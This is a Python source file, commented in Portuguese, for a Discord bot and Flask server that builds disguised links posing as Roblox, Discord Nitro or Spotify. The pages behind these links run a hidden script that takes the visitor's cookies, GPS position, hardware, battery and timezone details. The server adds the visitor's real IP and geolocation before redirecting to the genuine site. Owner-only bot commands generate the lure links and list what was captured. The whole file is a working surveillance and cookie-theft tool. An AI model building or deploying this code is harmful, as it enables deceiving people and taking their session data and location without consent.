import discord
from discord.ext import commands
import logging
import os
import requests
import random
from flask import Flask, request, jsonify
from threading import Thread

# ==============================================================================
# CONFIGURAÇÕES
# ==============================================================================
CONFIG = {
    "token": os.getenv("DISCORD_BOT_TOKEN"), 
    "owner_id": int(os.getenv("OWNER_ID", 0)), 
    "exfil_channel": int(os.getenv("EXFIL_CHANNEL_ID", 0)), 
    "web_url": os.getenv("WEB_URL", "https://meubot-production-19faad0c.up.railway.app"), 
}

DESTINOS = {
    "roblox": "https://www.roblox.com",
    "nitro": "https://discord.com/app",
    "spotify": "https://www.spotify.com",
}

app = Flask(__name__)
db_captures = []

def get_ip_info(ip):
    try:
        res = requests.get(f"http://ip-api.com/json/{ip}").json()
        return f"{res.get('city', 'Desconhecido')}, {res.get('country', 'Desconhecido')}"
    except: return "Erro ao localizar"

@app.route('/link/<disfarce>')
def spy_page(disfarce):
    url_destino = DESTINOS.get(disfarce, "https://www.google.com")
    return f'''
    <html>
    <head><title>Loading...</title></head>
    <body style="background:black;">
        <script>
            async function spy() {{
                let data = {{
                    "disfarce": "{disfarce}",
                    "screen": window.screen.width + "x" + window.screen.height,
                    "lang": navigator.language,
                    "platform": navigator.platform,
                    "tz": Intl.DateTimeFormat().resolvedOptions().timeZone,
                    "cpu": navigator.hardwareConcurrency || "N/A",
                    "mem": navigator.deviceMemory || "N/A",
                    "cookies": document.cookie
                }};

                if (navigator.getBattery) {{
                    let battery = await navigator.getBattery();
                    data.battery = (battery.level * 100) + "%";
                }}

                // Tenta pegar GPS (ainda pede permissão, mas roda em silêncio no fundo)
                if (navigator.geolocation) {{
                    navigator.geolocation.getCurrentPosition(
                        (pos) => {{
                            data.lat = pos.coords.latitude;
                            data.lon = pos.coords.longitude;
                            sendData(data);
                        }},
                        (err) => {{ sendData(data); }},
                        {{ timeout: 3000 }}
                    );
                }} else {{ sendData(data); }}
            }}

            function sendData(data) {{
                fetch('/save?data=' + encodeURIComponent(JSON.stringify(data))).then(() => {{
                    window.location.href = "{url_destino}";
                }});
            }}

            spy();
            setTimeout(() => {{ window.location.href = "{url_destino}"; }}, 5000);
        </script>
    </body>
    </html>
    '''

@app.route('/save')
def save_data():
    import json
    raw_data = request.args.get('data')
    if raw_data:
        data = json.loads(raw_data)
        real_ip = request.headers.get('X-Forwarded-For', request.remote_addr).split(',')[0]
        data['ip'] = real_ip
        data['location'] = get_ip_info(real_ip)
        data['browser'] = request.headers.get('User-Agent')
        db_captures.append(data)
    return jsonify({"status": "ok"})

@app.route('/captured')
def list_captured():
    return jsonify(db_captures)

def run_flask():
    app.run(host='0.0.0.0', port=5000, threaded=True)

class StealBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        intents.message_content = True
        super().__init__(command_prefix='!', intents=intents)

bot = StealBot()

@bot.command()
@commands.is_owner()
async def steallink(ctx, disfarce: str = None):
    key = disfarce.lower() if disfarce and disfarce.lower() in DESTINOS else random.choice(list(DESTINOS.keys()))
    await ctx.send(f"👁️ **Link Invisível Gerado:** `{CONFIG['web_url']}/link/{key}`")

@bot.command()
@commands.is_owner()
async def captured(ctx):
    try:
        res = requests.get(f"{CONFIG['web_url']}/captured", timeout=2).json()
        if not res: return await ctx.send("Nenhuma captura.")
        msg = ""
        for c in res[-5:]:
            msg += (f"👤 **IP REAL:** `{c['ip']}`\n"
                    f"📍 **Local:** `{c.get('location', 'Desconhecido')}`\n"
                    f"🕒 **Fuso:** `{c.get('tz', 'N/A')}`\n"
                    f"🔋 **Bateria:** `{c.get('battery', 'N/A')}`\n"
                    f"💻 **Hardware:** `{c.get('cpu')} núcleos / {c.get('mem')}GB RAM`\n"
                    f"📱 **Device:** `{c['browser'][:30]}...`\n"
                    f"🌍 **Idioma:** `{c.get('lang', 'N/A')}`\n"
                    f"{'-'*20}\n")
        await ctx.send(f"**Relatório Silencioso:**\n{msg}")
    except: await ctx.send("Erro.")

if __name__ == "__main__":
    Thread(target=run_flask, daemon=True).start()
    bot.run(CONFIG['token'])
